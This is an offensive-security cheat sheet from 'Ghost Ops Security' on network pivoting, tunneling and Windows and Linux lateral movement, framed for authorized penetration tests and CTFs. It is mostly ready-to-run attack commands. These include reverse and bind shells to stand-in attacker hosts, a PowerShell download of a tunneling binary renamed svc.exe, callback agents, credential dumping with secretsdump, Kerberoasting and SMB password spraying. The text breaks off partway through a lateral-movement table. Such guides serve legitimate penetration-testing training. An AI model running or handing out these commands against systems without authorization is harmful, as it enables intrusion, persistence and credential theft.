# Ghost Ops Security
## TUNNELING · PIVOTING · LATERAL MOVEMENT
### Complete Operator Cheat Sheet — Linux & Windows

A comprehensive operator's guide to Pivoting, Tunneling, and Lateral Movement. Featuring SSH, Chisel, Ligolo-ng, and native Windows techniques for OSCP, CTFs, and Red Team engagements.

> **CLASSIFICATION:** Authorized Penetration Testing Use Only  
> **Author:** Ghost Ops Security LLC | Veteran-Owned Offensive Security

---

## TABLE OF CONTENTS

|§|Section|
|---|---|
|[§0](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#0--core-concepts--decision-framework)|Core Concepts & Decision Framework|
|[§1](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#1--ssh-tunneling)|SSH Tunneling (Local / Remote / Dynamic / Multi-Hop)|
|[§2](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#2--sshuttle-vpn-over-ssh)|sshuttle — VPN-over-SSH|
|[§3](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#3--chisel-tcpudp-over-httpwebsockets)|Chisel — TCP/UDP over HTTP/WebSockets|
|[§4](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#4--ligolo-ng-tun-interface-pivoting)|Ligolo-ng — TUN Interface Pivoting|
|[§5](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#5--socat-swiss-army-knife-relay)|Socat — Swiss Army Knife Relay|
|[§6](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#6--proxychains-configuration)|Proxychains Configuration|
|[§7](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#7--windows-native-tunneling)|Windows Native Tunneling|
|[§8](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#8--lateral-movement-windows)|Lateral Movement: Windows|
|[§9](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#9--lateral-movement-linux)|Lateral Movement: Linux|
|[§10](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#10--c2-traffic-tunneling--evasion)|C2 Traffic Tunneling & Evasion|
|[§11](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#11--metasploit-pivoting--routing)|Metasploit Pivoting & Routing|
|[§12](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#12--modern-c2-pivot-techniques)|Modern C2 Pivot Techniques (Sliver / Havoc)|
|[§13](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#13--tool-selection-quick-reference)|Tool Selection Quick Reference|
|[§14](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#14--opsec-considerations)|OPSEC Considerations|
|[§15](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#15--detection-bypass--evasion)|Detection Bypass & Evasion|
|[§16](https://claude.ai/chat/a0d49c89-2ede-4f9d-a9fd-923120852676#16--master-command-reference)|Master Command Reference|

---

## §0 — CORE CONCEPTS & DECISION FRAMEWORK

### Terminology

|Term|Definition|
|---|---|
|**Pivoting**|Using a compromised host as a relay to reach otherwise unreachable network segments|
|**Tunneling**|Encapsulating traffic inside another protocol (SSH, HTTP, DNS, ICMP) to bypass controls|
|**Port Forwarding**|Redirecting traffic from one IP:port to another — local or remote|
|**Lateral Movement**|Authenticating/exploiting additional hosts within the same or adjacent network segment|
|**Proxy Chaining**|Routing traffic through multiple compromised hosts sequentially to deepen access|

---

### Network Architecture Mental Model

```
╔═══════════════════════════════════════════════════════════════════════════════════╗
║                         TYPICAL ENGAGEMENT TOPOLOGY                               ║
╠═══════════════════════════════════════════════════════════════════════════════════╣
║                                                                                   ║
║   [ ATTACKER BOX ]          [ DMZ / PERIMETER ]        [ INTERNAL NETWORK ]       ║
║   ┌─────────────┐           ┌─────────────────┐        ┌─────────────────────┐    ║
║   │  Kali Linux │           │  Web Server     │        │  DC  10.10.10.1     │    ║
║   │  10.50.x.x  │──SSH/HTTP▶│  192.168.1.10   │        │  DB  10.10.10.5     │    ║
║   │             │           │  (PIVOT HOST)   │        │  WS  10.10.10.20-99 │    ║
║   └─────────────┘           └────────┬────────┘        └────────────────────-┘    ║
║                                      │                           ▲                ║
║                                      │   TUNNEL / SOCKS PROXY    │                ║
║                                      └───────────────────────────┘                ║
║                                                                                   ║
║   ATTACKER → cannot reach 10.10.10.0/24 directly                                  ║
║   PIVOT     → can reach both 192.168.1.0/24 AND 10.10.10.0/24                     ║
║   GOAL      → route attacker traffic through pivot to reach internal network      ║
╚═══════════════════════════════════════════════════════════════════════════════════╝
```

---

### When to Pivot — Decision Tree

```
                      ┌─────────────────────────────────┐
                      │   Can you reach your target      │
                      │   directly from attacker box?    │
                      └──────────────┬──────────────────┘
                                     │
                     ┌───────────────┴───────────────┐
                     ▼                               ▼
                    YES                              NO
                     │                               │
                     ▼                               ▼
            ┌────────────────┐            ┌──────────────────────┐
            │ Attack directly│            │ Do you have a shell   │
            │ No pivot needed│            │ on a host that CAN   │
            └────────────────┘            │ reach the target?    │
                                          └──────────┬───────────┘
                                                     │
                                      ┌──────────────┴──────────────┐
                                      ▼                             ▼
                                     YES                            NO
                                      │                             │
                                      ▼                             ▼
                           ┌─────────────────────┐      ┌───────────────────────┐
                           │ What is available    │      │ Enumerate further:    │
                           │ on pivot host?       │      │ - ARP cache           │
                           └──────────┬──────────┘      │ - Route table         │
                                      │                  │ - DHCP leases         │
              ┌───────────────────────┼──────────────┐   └───────────────────────┘
              ▼                       ▼              ▼
         SSH OPEN              HTTP/HTTPS          NO EGRESS
              │                OUTBOUND            ALLOWED
              ▼                     │                 │
      SSH -D (SOCKS)                ▼                 ▼
      SSH -L (Local FWD)         CHISEL          DNS/ICMP
      SSH -R (Reverse)           LIGOLO-NG       TUNNELING
      sshuttle                   rpivot          dnscat2/ptunnel
```

---

### Reconnaissance Before Pivoting

**OS:** Linux & Windows | **When:** Immediately after getting initial shell | **Why:** You must know what subnets exist before you can route to them

```bash
# ══════════ LINUX ══════════
ip addr show                          # All interfaces + IPs
ip route show                         # Routing table — look for non-default routes
arp -a                                # ARP cache — hosts already talked to
cat /etc/hosts                        # Static mappings
ss -tulnp                             # Listening services
cat /proc/net/tcp                     # Raw TCP connection table
cat /proc/net/fib_trie                # Kernel routing tree (all subnets)

# Sweep for live hosts (no tools)
for i in $(seq 1 254); do
  ping -c1 -W1 10.10.10.$i &>/dev/null && echo "ALIVE: 10.10.10.$i"
done

# ARP sweep (requires arp-scan)
arp-scan -l                           # Local segment
arp-scan -I eth0 10.10.10.0/24

# Read DHCP leases for network info
cat /var/lib/dhcp/dhclient.leases
cat /var/lib/dhcpcd/*/lease
```

```powershell
# ══════════ WINDOWS ══════════
ipconfig /all                         # All interfaces + DNS
route print                           # Routing table
arp -a                                # ARP cache
netstat -ano                          # All connections with PIDs
net view /all /domain                 # Domain hosts via NetBIOS
Get-NetIPConfiguration                # PowerShell — all IP configs
Get-NetRoute                          # PowerShell — routing table
Get-NetNeighbor                       # PowerShell — ARP/ND cache

# Port sweep PowerShell (no tools)
1..254 | ForEach-Object {
  $ip = "10.10.10.$_"
  if (Test-Connection $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
    Write-Host "ALIVE: $ip" -ForegroundColor Green
  }
}
```

---

## §1 — SSH TUNNELING

### Architecture Overview

```
╔══════════════════════════════════════════════════════════════════════╗
║                    SSH TUNNEL TYPES                                   ║
╠══════════════════════════════════════════════════════════════════════╣
║                                                                      ║
║  LOCAL PORT FORWARD (-L)                                             ║
║  ┌─────────────┐    SSH Tunnel     ┌──────────┐    TCP    ┌──────┐   ║
║  │  ATTACKER   │◀══════════════════│  PIVOT   │──────────▶│TARGET│   ║
║  │ :8080 LISTEN│══════════════════▶│          │           │ :80  │   ║
║  └─────────────┘                   └──────────┘           └──────┘   ║
║  curl localhost:8080 → hits TARGET:80                                ║
║                                                                      ║
║  REMOTE PORT FORWARD (-R)                                            ║
║  ┌─────────────┐    SSH Tunnel     ┌──────────┐    TCP    ┌──────┐   ║
║  │  ATTACKER   │◀══════════════════│  PIVOT   │◀──────────│TARGET│   ║
║  │ :4444 LISTEN│══════════════════▶│          │           │      │   ║
║  └─────────────┘                   └──────────┘           └──────┘   ║
║  Pivot initiates — bypasses inbound firewall on attacker             ║
║                                                                      ║
║  DYNAMIC / SOCKS (-D)                                                ║
║  ┌─────────────┐    SSH Tunnel     ┌──────────┐   ANY     ┌──────┐   ║
║  │  ATTACKER   │◀══════════════════│  PIVOT   │──────────▶│ ANY  │   ║
║  │:1080 SOCKS5 │══════════════════▶│          │  PROTO    │ HOST │   ║
║  └─────────────┘                   └──────────┘           └──────┘   ║
║  proxychains routes ALL tool traffic through pivot                   ║
╚══════════════════════════════════════════════════════════════════════╝
```

---

### 1.1 Local Port Forwarding (`-L`)

**OS:** Linux / Windows (OpenSSH)  
**When:** You have SSH creds/key to pivot host; need to reach an internal service from your attacker box  
**Why:** Exposes an internal port locally — run tools against it as if it were on localhost  
**OPSEC:** Generates SSH auth log on pivot; each connection logged; avoid mass scans

```bash
# Syntax: ssh -L [bind_addr:]local_port:target_host:target_port user@pivot

# Basic: attacker:8080 → pivot → 192.168.10.5:80
ssh -L 8080:192.168.10.5:80 user@pivot.host

# Bind on all interfaces (team server access)
ssh -L 0.0.0.0:8080:192.168.10.5:80 user@pivot.host

# Multiple forwards in one session
ssh -L 8080:10.0.1.5:80 \
    -L 8443:10.0.1.5:443 \
    -L 3306:10.0.1.10:3306 \
    -L 5432:10.0.1.10:5432 \
    user@pivot.host

# Background/silent tunnel (no shell)
ssh -fNT -L 8080:10.0.0.5:80 user@pivot.host

# Usage after setup:
curl http://127.0.0.1:8080            # Hits 192.168.10.5:80
sqlmap -u "http://127.0.0.1:8080/app?id=1"
```

---

### 1.2 Remote Port Forwarding (`-R`)

**OS:** Linux / Windows  
**When:** Pivot cannot receive inbound — must initiate outbound to attacker; bypasses inbound firewall  
**Why:** Reverse tunnel — pivot calls out, your box opens the listener  
**OPSEC:** SSH log on pivot when connection established; use port 443 to blend

```bash
# Run FROM pivot: opens port 8080 on ATTACKER → routes to 192.168.1.5:80
ssh -R 8080:192.168.1.5:80 attacker@attacker.host

# Bind on all attacker interfaces (edit /etc/ssh/sshd_config: GatewayPorts yes)
ssh -R 0.0.0.0:8080:192.168.1.5:80 attacker@attacker.host

# Reverse shell callback relay (pivot forwards your listener)
ssh -R 4444:127.0.0.1:4444 attacker@attacker.host
# Catch on attacker: nc -lvnp 4444

# Silent background
ssh -fNT -R 4444:127.0.0.1:4444 attacker@attacker.host
```

---

### 1.3 Dynamic Port Forwarding — SOCKS Proxy (`-D`)

**OS:** Linux / Windows  
**When:** Need to route any/all traffic through pivot — scan, browse, run any tool  
**Why:** Creates a SOCKS4/5 proxy; all proxychains-enabled tools route through pivot  
**OPSEC:** Each new connection creates a new SSH channel entry — avoid mass port scans

```bash
# Start SOCKS proxy on attacker:1080 routed through pivot
ssh -D 1080 -fNT user@pivot.host

# Specify SOCKS port explicitly
ssh -D 127.0.0.1:1080 -fNT user@pivot.host

# ── /etc/proxychains4.conf ──────────────────────────────
# dynamic_chain
# proxy_dns
# [ProxyList]
# socks5  127.0.0.1  1080
# ────────────────────────────────────────────────────────

# Route any tool through pivot
proxychains nmap -sT -Pn -p 22,80,443,445,3389,5985 10.10.10.0/24
proxychains curl http://192.168.10.5
proxychains crackmapexec smb 10.10.10.0/24 -u admin -p 'Pass123'
proxychains evil-winrm -i 192.168.10.20 -u admin -p 'P@ssw0rd'
proxychains python3 bloodhound-python -d domain.local -u user -p pass -c all -ns 10.10.10.1
proxychains impacket-secretsdump domain/admin:'pass'@10.10.10.5
```

---

### 1.4 SSH Jump Hosts — Multi-Hop Pivoting

**When:** Target is 2+ hops deep (Internet → DMZ → Internal → Isolated)

```
MULTI-HOP DIAGRAM

  [ATTACKER]──────SSH──────▶[PIVOT1]──────SSH──────▶[PIVOT2]──────SSH──────▶[TARGET]
  10.50.x.x               192.168.1.10            10.10.10.5              10.20.20.100
  
  Each jump is a separate SSH channel nested inside the previous
  Traffic: Attacker → encrypts inside P1 tunnel → encrypts inside P2 tunnel → TARGET
```

```bash
# Single jump (-J flag)
ssh -J pivot1_user@pivot1.host target_user@target.internal

# Multi-hop chain
ssh -J user@pivot1,user@pivot2,user@pivot3 user@deep.internal

# Dynamic SOCKS through multi-hop (reach deep.internal's subnet)
ssh -J user@pivot1 -D 1080 -fNT user@pivot2

# ~/.ssh/config persistent config
Host pivot1
    HostName 192.168.1.10
    User pentest
    IdentityFile ~/.ssh/id_rsa
    ServerAliveInterval 60

Host pivot2
    HostName 10.10.10.5
    User svcaccount
    ProxyJump pivot1

Host target
    HostName 10.20.20.100
    User admin
    ProxyJump pivot1,pivot2

# Connect: ssh target  (automatically chains through pivot1 → pivot2)

# SCP through jump chain
scp -J pivot1,pivot2 /local/file user@target:/remote/path
scp -J pivot1 user@target:/etc/passwd /tmp/
```

---

## §2 — SSHUTTLE (VPN-over-SSH)

**OS:** Linux attacker; SSH server on pivot  
**When:** Need transparent routing to remote subnets — no proxychains overhead  
**Why:** Routes entire subnets through SSH; firewall sees SSH; transparent to tools  
**OPSEC:** SSH traffic only; no proxy headers leaking; requires root on attacker

```
SSHUTTLE ARCHITECTURE

  ┌───────────────────────────────────────────────────────────────────┐
  │                                                                   │
  │  [ATTACKER]              [PIVOT/SSH SERVER]     [INTERNAL NET]    │
  │  iptables rules          Python/SSH relay       10.10.10.0/24     │
  │  redirect all            receives traffic    ┌──10.10.10.1        │
  │  10.10.10.0/24 ──SSH──▶  forwards natively  ├──10.10.10.5         │
  │  traffic to              (no SOCKS needed)   └──10.10.10.20       │
  │  sshuttle                                                         │
  │                                                                   │
  │  Result: nmap 10.10.10.5 ← works without proxychains              │
  └───────────────────────────────────────────────────────────────────┘
```

```bash
# Install
pip install sshuttle
# or: apt install sshuttle

# Route single subnet through pivot
sshuttle -r user@pivot.host 10.10.10.0/24

# Multiple subnets
sshuttle -r user@pivot.host 10.10.10.0/24 192.168.1.0/24

# Exclude pivot host itself (critical — prevents SSH loop)
sshuttle -r user@pivot.host 10.10.10.0/24 -x pivot.host

# Route ALL traffic (careful — reroutes your own internet traffic too)
sshuttle -r user@pivot.host 0.0.0.0/0 -x pivot.host

# Include DNS tunneling (resolves internal names)
sshuttle --dns -r user@pivot.host 10.10.10.0/24

# Using SSH key + custom port
sshuttle -r user@pivot.host:2222 --ssh-cmd 'ssh -i ~/.ssh/id_rsa' 10.0.0.0/8

# Background
sshuttle -r user@pivot.host 10.10.10.0/24 --daemon --pidfile /tmp/ss.pid

# After sshuttle — tools work WITHOUT proxychains:
nmap -sV -p 445,3389,5985 10.10.10.0/24
curl http://10.10.10.5
evil-winrm -i 10.10.10.20 -u admin -p 'Password1'
```

---

## §3 — CHISEL (TCP/UDP over HTTP/WebSockets)

**OS:** Linux / Windows (single binary for each)  
**When:** SSH blocked but HTTP/HTTPS allowed outbound; need SOCKS proxy without SSH  
**Why:** Tunnels over HTTP WebSockets; firewall sees normal HTTP/HTTPS traffic  
**OPSEC:** Use port 443 + TLS; add authentication; blend with normal web traffic timing

```
CHISEL ARCHITECTURE

  [ATTACKER - CHISEL SERVER]              [PIVOT - CHISEL CLIENT]
  ┌────────────────────────────┐          ┌──────────────────────────┐
  │  ./chisel server           │◀─HTTP/WS─│  ./chisel client         │
  │  -p 443 --reverse          │          │  attacker:443 R:socks    │
  │                            │          │                          │
  │  SOCKS5 :1080 opens HERE ◀─┼──────────┼─ Client registers        │
  │  (reverse proxy)           │          │  reverse SOCKS tunnel    │
  └────────────────────────────┘          └──────────────────────────┘
  
  Firewall sees: pivot → port 443 HTTPS outbound = ALLOWED
  Reality: full SOCKS5 proxy back to attacker
```

```bash
# ─────────────────────────────────────────────────────────────
# SERVER SIDE (on attacker or VPS)
# Download: https://github.com/jpillora/chisel/releases
# ─────────────────────────────────────────────────────────────

# Basic server
./chisel server -p 8080 --reverse

# Production: TLS + auth on 443
./chisel server -p 443 --reverse \
    --tls-domain yourdomain.com \
    --auth ghostops:S3cur3P@ss

# Self-signed TLS (no domain needed)
./chisel server -p 443 --reverse \
    --tls-key server.key \
    --tls-cert server.crt \
    --auth user:pass

# ─────────────────────────────────────────────────────────────
# CLIENT SIDE (on compromised pivot)
# ─────────────────────────────────────────────────────────────

# REVERSE SOCKS5 (most common for pivoting)
# Creates SOCKS5 proxy on ATTACKER at 127.0.0.1:1080
./chisel client attacker.host:8080 R:socks

# With auth
./chisel client --auth ghostops:S3cur3P@ss attacker.host:443 R:socks

# Specific reverse port forward (expose internal RDP to attacker)
./chisel client attacker.host:8080 R:3389:192.168.10.20:3389

# Multiple tunnels in one client
./chisel client attacker.host:8080 \
    R:socks \
    R:3389:10.10.10.20:3389 \
    R:8443:10.10.10.5:443

# Local forward (attacker:3306 → internal MySQL)
./chisel client attacker.host:8080 3306:10.10.10.5:3306

# ─────────────────────────────────────────────────────────────
# WINDOWS PIVOT (PowerShell delivery)
# ─────────────────────────────────────────────────────────────
IWR -Uri http://attacker.host/chisel.exe -OutFile C:\Windows\Temp\svc.exe
C:\Windows\Temp\svc.exe client attacker.host:8080 R:socks

# ─────────────────────────────────────────────────────────────
# USE WITH PROXYCHAINS
# ─────────────────────────────────────────────────────────────
# /etc/proxychains4.conf
# socks5  127.0.0.1  1080

proxychains crackmapexec smb 10.10.10.0/24 -u admin -p 'Password1'
proxychains impacket-psexec domain/admin@10.10.10.20
```

---

## §4 — LIGOLO-NG (TUN Interface Pivoting)

**OS:** Linux proxy (attacker); Linux or Windows agent (pivot)  
**When:** Need native routing without proxychains — fastest, cleanest option  
**Why:** Creates a real TUN interface on attacker — your OS routes traffic natively  
**OPSEC:** TLS-encrypted; agent calls out (like normal HTTPS); gold standard for engagements

```
LIGOLO-NG ARCHITECTURE

  ┌──────────────────────────────────────────────────────────────────────┐
  │                                                                      │
  │  [ATTACKER]                [PIVOT]              [INTERNAL NETWORK]   │
  │  ┌───────────┐             ┌───────────┐         ┌───────────────┐   │
  │  │ligolo     │◀───TLS443───│ agent     │         │ DC  10.10.10.1│   │
  │  │proxy      │             │           │─────────│ DB  10.10.10.5│   │
  │  │           │             │           │         │ WS  10.10.10.x│   │
  │  │TUN: ligolo│             └───────────┘         └───────────────┘   │
  │  └───────────┘                                                       │
  │       │                                                              │
  │  ip route add 10.10.10.0/24 dev ligolo                               │
  │       │                                                              │
  │       ▼                                                              │
  │  nmap 10.10.10.0/24  ← NO PROXYCHAINS — native TCP/UDP/ICMP          │
  │                                                                      │
  └──────────────────────────────────────────────────────────────────────┘
```

```bash
# ─────────────────────────────────────────────────────────────
# PROXY SETUP (attacker — run once per session)
# Download: https://github.com/nicocha30/ligolo-ng/releases
# ─────────────────────────────────────────────────────────────

# Create TUN interface
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Start proxy (self-signed cert)
./proxy -selfcert -laddr 0.0.0.0:443

# With real cert
./proxy -certfile cert.pem -keyfile key.pem -laddr 0.0.0.0:443

# ─────────────────────────────────────────────────────────────
# AGENT (deploy on pivot host)
# ─────────────────────────────────────────────────────────────

# Linux agent
./agent -connect attacker.host:443 -ignore-cert

# Background Linux
nohup ./agent -connect attacker.host:443 -ignore-cert &>/dev/null &

# Windows agent (PowerShell)
.\agent.exe -connect attacker.host:443 -ignore-cert

# Windows background
Start-Process -NoNewWindow -FilePath ".\agent.exe" -ArgumentList "-connect attacker.host:443 -ignore-cert"

# ─────────────────────────────────────────────────────────────
# LIGOLO CONSOLE (after agent connects to proxy)
# ─────────────────────────────────────────────────────────────
ligolo-ng » session                   # List connected agents
ligolo-ng » 1                         # Select session 1
[Agent: CORP\pivot01] » ifconfig      # Show agent network interfaces
[Agent: CORP\pivot01] » start         # Activate tunnel

# ─────────────────────────────────────────────────────────────
# ROUTE SETUP (attacker — new terminal)
# ─────────────────────────────────────────────────────────────
sudo ip route add 10.10.10.0/24 dev ligolo
sudo ip route add 192.168.1.0/24 dev ligolo
sudo ip route add 172.16.0.0/16 dev ligolo

# Verify routes
ip route show dev ligolo

# ─────────────────────────────────────────────────────────────
# NOW USE NATIVELY (no proxychains!)
# ─────────────────────────────────────────────────────────────
nmap -sV -sC -p- 10.10.10.20
nmap -sU -p 53,161 10.10.10.1
evil-winrm -i 10.10.10.20 -u admin -p 'Password1'
impacket-psexec domain/admin:'pass'@10.10.10.20
xfreerdp /v:10.10.10.20 /u:admin /p:'Password1' /cert:ignore
bloodhound-python -d domain.local -u user -p pass -c all -ns 10.10.10.1

# ─────────────────────────────────────────────────────────────
# LISTENERS — catch reverse shells FROM internal hosts
# ─────────────────────────────────────────────────────────────
[Agent: pivot01] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
# Internal host runs: bash -i >& /dev/tcp/PIVOT_IP/4444 0>&1
# Your netcat on attacker catches it: nc -lvnp 4444

# ─────────────────────────────────────────────────────────────
# MULTI-HOP — chain second pivot through first
# ─────────────────────────────────────────────────────────────
```

```
MULTI-HOP LIGOLO DIAGRAM

  [ATTACKER]                [PIVOT1]              [PIVOT2]           [DEEP INTERNAL]
  ligolo proxy ◀──TLS443────agent1               agent2              192.168.3.x
  TUN: ligolo                 │                    │
  route: 10.10.10.0/24 ───────┘                    │
                              │                    │
  # After pivot1 connected:   │                    │
  ip route add 10.10.10.0/24 dev ligolo            │
                              │                    │
  # pivot2 connects to attacker VIA pivot1 route:  │
  # (on pivot2): ./agent -connect 10.50.x.x:443    │
  ip route add 192.168.3.0/24 dev ligolo ──────────┘
```

```bash
# After adding route for pivot1's internal net (10.10.10.0/24):
# On pivot2 (reached via ligolo route):
./agent -connect ATTACKER_IP:443 -ignore-cert

# Select pivot2 in console, add its internal routes
sudo ip route add 192.168.3.0/24 dev ligolo
```

---

## §5 — SOCAT (Swiss Army Knife Relay)

**OS:** Linux primary; Windows via socat.exe or ncat  
**When:** Quick port relay without extra tools; bounce shells; TTY upgrade  
**Why:** Bidirectional relay between any socket types — flexible one-liner pivots

```bash
# ─────────────────────────────────────────────────────────────
# PORT RELAY / PIVOT
# ─────────────────────────────────────────────────────────────

# Forward pivot:8080 → target:80
socat TCP-LISTEN:8080,fork TCP:192.168.10.5:80

# Relay incoming on pivot:4444 to attacker:4444 (reverse shell relay)
socat TCP-LISTEN:4444,fork TCP:attacker.host:4444

# UDP relay (useful for DNS)
socat UDP-LISTEN:53,fork UDP:8.8.8.8:53

# ─────────────────────────────────────────────────────────────
# SHELL RELAY
# ─────────────────────────────────────────────────────────────

# Bind shell (target listens, attacker connects)
socat TCP-LISTEN:4444,reuseaddr EXEC:/bin/bash
# Attacker: socat - TCP:target.host:4444

# Full PTY bind shell
socat TCP-LISTEN:4444,reuseaddr EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# Reverse shell with PTY
socat TCP:attacker.host:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# ─────────────────────────────────────────────────────────────
# SHELL UPGRADE (upgrade dumb shell to full TTY)
# ─────────────────────────────────────────────────────────────
# On attacker: socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# On target:   socat TCP:attacker.host:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# ─────────────────────────────────────────────────────────────
# FILE TRANSFER
# ─────────────────────────────────────────────────────────────
# Sender:   socat -u FILE:send_file TCP-LISTEN:4444
# Receiver: socat -u TCP:sender_host:4444 FILE:recv_file,create
```

---

## §6 — PROXYCHAINS CONFIGURATION

**OS:** Linux  
**When:** Routing tool traffic through any SOCKS proxy (Chisel, SSH -D, Metasploit)

```bash
# /etc/proxychains4.conf
# ─────────────────────────────────────────────────────────────
# CHAIN TYPE — choose one:
# strict_chain   = all proxies in order, abort if any down
# dynamic_chain  = skip dead proxies (recommended for ops)
# random_chain   = random order (anonymity use)

dynamic_chain
proxy_dns                    # Resolve DNS through proxy (critical)
tcp_read_time_out 15000
tcp_connect_time_out 8000
quiet_mode                   # Suppress per-connection messages

[ProxyList]
socks5  127.0.0.1  1080      # Chisel/SSH -D proxy
# socks5  127.0.0.1  1081    # Second hop (add for chain)
# http    127.0.0.1  8080    # HTTP proxy (Burp etc)
```

```bash
# ─────────────────────────────────────────────────────────────
# USAGE PATTERNS
# ─────────────────────────────────────────────────────────────

# Discovery (TCP connect only — SYN scan requires raw sockets)
proxychains4 -q nmap -sT -Pn -n --open -p 22,80,443,445,3389,5985,8080,8443 10.10.10.0/24

# Version + scripts on single host
proxychains4 nmap -sT -sV -sC -Pn -p- --min-rate=500 10.10.10.20

# Web app testing
proxychains4 curl -s http://10.10.10.5/api/v1/users
proxychains4 sqlmap -u "http://10.10.10.5/app?id=1" --batch --dbs

# SMB / Active Directory
proxychains4 crackmapexec smb 10.10.10.0/24 -u admin -p 'Password1' --shares
proxychains4 impacket-secretsdump domain/admin:'pass'@10.10.10.5
proxychains4 bloodhound-python -d corp.local -u user -p pass -c all -ns 10.10.10.1

# Kerberos tools
proxychains4 impacket-getTGT corp.local/user:'pass'
proxychains4 impacket-GetUserSPNs corp.local/user:'pass' -request

# Alternate proxychains config file
proxychains4 -f /tmp/custom_proxychains.conf nmap -sT 10.10.10.20

# Multi-hop chain (update proxychains.conf):
# socks5 127.0.0.1 1080   ← first hop (SSH to pivot1)
# socks5 127.0.0.1 1081   ← second hop (Chisel from pivot1 to pivot2)
```

---

## §7 — WINDOWS NATIVE TUNNELING

### 7.1 netsh Port Proxy (No Extra Tools)

**OS:** Windows (requires Administrator)  
**When:** No external tools available; locked-down environment; need persistent forward  
**Why:** Built-in Windows — no AV/EDR signatures for the binary itself  
**OPSEC:** Leaves entries in registry; logged in Event Log; **must clean up after engagement**

```cmd
:: ─────────────────────────────────────────────────────────────
:: ADD PORT PROXY
:: ─────────────────────────────────────────────────────────────

:: Listen on all interfaces:8080, forward to 10.10.10.5:80
netsh interface portproxy add v4tov4 ^
    listenport=8080 ^
    listenaddress=0.0.0.0 ^
    connectport=80 ^
    connectaddress=10.10.10.5

:: RDP relay — expose internal RDP to network
netsh interface portproxy add v4tov4 ^
    listenport=33389 ^
    listenaddress=0.0.0.0 ^
    connectport=3389 ^
    connectaddress=10.10.10.20

:: List all proxies
netsh interface portproxy show all

:: ─────────────────────────────────────────────────────────────
:: FIREWALL RULE (allow inbound to your listener)
:: ─────────────────────────────────────────────────────────────
netsh advfirewall firewall add rule ^
    name="GhostOps_Test" ^
    dir=in action=allow ^
    protocol=tcp ^
    localport=8080

:: ─────────────────────────────────────────────────────────────
:: CLEANUP (ALWAYS DO THIS)
:: ─────────────────────────────────────────────────────────────
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="GhostOps_Test"
netsh interface portproxy reset             :: Nuclear — removes ALL proxy rules
```

---

### 7.2 plink.exe (Windows SSH Client)

**OS:** Windows — PuTTY CLI SSH client  
**When:** No OpenSSH; need SSH tunnel from Windows host  
**OPSEC:** Same as SSH — logged on pivot host

```cmd
:: Download: https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html

:: Dynamic SOCKS proxy
plink.exe -D 1080 -N -ssh user@pivot.host

:: Local port forward
plink.exe -L 8080:192.168.10.5:80 user@pivot.host

:: Remote port forward (reverse)
plink.exe -R 4444:127.0.0.1:4444 user@attacker.host

:: Non-interactive (bypass host key prompt)
echo y | plink.exe -D 1080 -N -ssh user@pivot.host

:: With key file (.ppk format)
plink.exe -batch -D 1080 -N -ssh -i key.ppk user@pivot.host
```

---

### 7.3 Windows OpenSSH (Windows 10 / Server 2019+)

**OS:** Windows 10 1809+ / Server 2019+

```powershell
# Check availability
Get-WindowsCapability -Online | Where-Object Name -like 'OpenSSH*'
Get-Service ssh-agent, sshd

# Install client (admin required)
Add-WindowsCapability -Online -Name OpenSSH.Client~~~~0.0.1.0

# Identical syntax to Linux SSH
ssh -D 1080 -fNT user@pivot.host
ssh -L 8080:10.10.10.5:80 user@pivot.host
ssh -R 4444:127.0.0.1:4444 user@attacker.host
ssh -J pivot1 user@target.internal
```

---

### 7.4 PowerShell TCP Relay (Pure LOL)

**OS:** Windows — no admin required for localhost binds

```powershell
# Single-connection TCP relay (quick ops use)
function Invoke-TCPRelay {
    param($ListenPort, $TargetHost, $TargetPort)
    $listener = [System.Net.Sockets.TcpListener]::new([IPAddress]::Any, $ListenPort)
    $listener.Start()
    Write-Host "[*] Listening on $ListenPort"
    $client = $listener.AcceptTcpClient()
    $dest = [System.Net.Sockets.TcpClient]::new($TargetHost, $TargetPort)
    $cs = $client.GetStream(); $ds = $dest.GetStream()
    $buf = New-Object byte[] 65536
    while ($client.Connected -and $dest.Connected) {
        if ($cs.DataAvailable) { $n=$cs.Read($buf,0,$buf.Length); $ds.Write($buf,0,$n) }
        if ($ds.DataAvailable) { $n=$ds.Read($buf,0,$buf.Length); $cs.Write($buf,0,$n) }
        Start-Sleep -Milliseconds 10
    }
    $listener.Stop()
}

Invoke-TCPRelay -ListenPort 8080 -TargetHost 10.10.10.5 -TargetPort 80
```

---

## §8 — LATERAL MOVEMENT: WINDOWS

### Movement Method Overview

```
╔═════════════════════════════════════════════════════════════════════════════╗
║              WINDOWS LATERAL MOVEMENT DECISION MATRIX                       ║
╠═══════════════════════╦═════════════╦═════════════════╦═════════════════════╣
║ METHOD                ║ PORT        ║ REQUIREMENT     ║ NOISE LEVEL         ║
╠═══════════════════════╬═════════════╬═════════════════╬═════════════════════╣
║ PsExec                ║ 445 (SMB)   ║ Admin, ADMIN$   ║ ████████ HIGH       ║
║ smbexec               ║ 445 (SMB)   ║ Admin, SMB      ║ ██████   MED-HIGH   ║
